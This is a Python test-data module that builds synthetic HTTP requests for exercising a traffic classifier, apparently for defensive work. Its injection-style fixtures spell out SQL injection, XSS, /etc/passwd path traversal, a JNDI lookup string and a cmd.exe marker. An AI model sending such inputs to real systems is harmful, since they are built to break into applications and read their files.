"""
Generators for synthetic benign and attack-like *test* inputs.

Safety boundary
---------------
All strings below are non-functional patterns for classifier testing.
They are not exploit payloads, malware, or procedures for attacking systems.
"""

from __future__ import annotations

import itertools
from typing import Iterator

from anti_ai_hacker.models import TrafficLabel, TrafficSample

_ID = itertools.count(1)


def _next_id(prefix: str) -> str:
    return f"{prefix}-{next(_ID):04d}"


def benign_samples(count: int = 20, start_ts: int = 1_700_000_000_000) -> list[TrafficSample]:
    """Legitimate-looking synthetic HTTP-like requests."""
    templates = [
        ("GET", "/api/health", "", {"accept": "application/json"}),
        ("GET", "/api/users/42", "", {"accept": "application/json", "authorization": "Bearer demo"}),
        ("POST", "/api/search", '{"q":"notebooks","limit":10}', {"content-type": "application/json"}),
        ("GET", "/static/app.css", "", {"accept": "text/css"}),
        ("POST", "/api/login", '{"username":"alice","password":"demo-only"}', {"content-type": "application/json"}),
        ("GET", "/api/orders?page=1&size=20", "", {"accept": "application/json"}),
        ("HEAD", "/api/status", "", {}),
        ("OPTIONS", "/api/search", "", {"origin": "https://example.test"}),
    ]
    out: list[TrafficSample] = []
    for i in range(count):
        method, path, body, headers = templates[i % len(templates)]
        out.append(
            TrafficSample(
                sample_id=_next_id("benign"),
                method=method,
                path=path,
                headers=dict(headers),
                body=body,
                timestamp_ms=start_ts + i * 250,
                label=TrafficLabel.BENIGN,
                scenario="benign_baseline",
            )
        )
    return out


def malformed_payload_samples(start_ts: int = 1_700_000_100_000) -> list[TrafficSample]:
    """Malformed / unbalanced synthetic bodies and paths (not real exploits)."""
    cases = [
        ("POST", "/api/ingest", '{"items":[1,2,3', "unbalanced_json"),
        ("POST", "/api/ingest", "<root><child></root>", "broken_markup"),
        ("GET", "/api/((((", "", "unbalanced_path"),
        ("PUT", "/api/data", "{{{{ not json }}}} [[[", "delimiter_noise"),
        ("POST", "/api/upload", "\x00\x01\x02binary-looking", "control_bytes"),
    ]
    out: list[TrafficSample] = []
    for i, (method, path, body, scenario) in enumerate(cases):
        out.append(
            TrafficSample(
                sample_id=_next_id("malformed"),
                method=method,
                path=path,
                headers={"content-type": "text/plain"},
                body=body,
                timestamp_ms=start_ts + i * 300,
                label=TrafficLabel.ATTACK_LIKE,
                scenario=scenario,
            )
        )
    return out


def injection_style_samples(start_ts: int = 1_700_000_200_000) -> list[TrafficSample]:
    """
    Injection-*style* marker strings for pattern matching tests only.

    These are inert classifier fixtures (keywords / placeholders), not working
    exploits or attack procedures.
    """
    cases = [
        ("GET", "/api/items?id=1 OR 1=1", "", "sql_style_query_marker"),
        ("POST", "/api/query", "UNION SELECT placeholder_columns", "sql_style_body_marker"),
        ("POST", "/api/admin", "DROP TABLE placeholder_name", "sql_style_drop_marker"),
        ("GET", "/search?q=<script>alert(1)</script>", "", "xss_style_marker"),
        ("GET", "/files?path=../../etc/passwd", "", "path_traversal_marker"),
        ("GET", "/x?u=${jndi:ldap://example.test/a}", "", "log_token_marker"),
        ("POST", "/api/run", "cmd.exe /c echo test-marker", "command_style_marker"),
        ("GET", "/page?redir=javascript:void(0)", "", "js_url_marker"),
    ]
    out: list[TrafficSample] = []
    for i, (method, path, body, scenario) in enumerate(cases):
        out.append(
            TrafficSample(
                sample_id=_next_id("inject"),
                method=method,
                path=path,
                headers={"content-type": "text/plain", "user-agent": "synth-test/1.0"},
                body=body,
                timestamp_ms=start_ts + i * 400,
                label=TrafficLabel.ATTACK_LIKE,
                scenario=scenario,
            )
        )
    return out


def rate_spike_samples(
    burst: int = 35,
    start_ts: int = 1_700_000_300_000,
) -> list[TrafficSample]:
    """Dense sequence of otherwise-benign requests to exercise rate heuristics."""
    out: list[TrafficSample] = []
    for i in range(burst):
        out.append(
            TrafficSample(
                sample_id=_next_id("rate"),
                method="GET",
                path="/api/health",
                headers={"accept": "application/json"},
                body="",
                timestamp_ms=start_ts + i * 10,  # many requests inside 1s window
                label=TrafficLabel.ATTACK_LIKE if i >= 20 else TrafficLabel.BENIGN,
                scenario="rate_spike_sequence",
                metadata={"burst_index": i},
            )
        )
    return out


def unusual_method_samples(start_ts: int = 1_700_000_400_000) -> list[TrafficSample]:
    """Rare HTTP methods as attack-like synthetic probes."""
    methods = ["TRACE", "CONNECT", "PROPFIND", "FOOBAR"]
    out: list[TrafficSample] = []
    for i, method in enumerate(methods):
        out.append(
            TrafficSample(
                sample_id=_next_id("method"),
                method=method,
                path="/api/probe",
                headers={},
                body="",
                timestamp_ms=start_ts + i * 500,
                label=TrafficLabel.ATTACK_LIKE,
                scenario="unusual_method",
            )
        )
    return out


def iter_all_attack_like() -> Iterator[TrafficSample]:
    yield from malformed_payload_samples()
    yield from injection_style_samples()
    yield from rate_spike_samples()
    yield from unusual_method_samples()
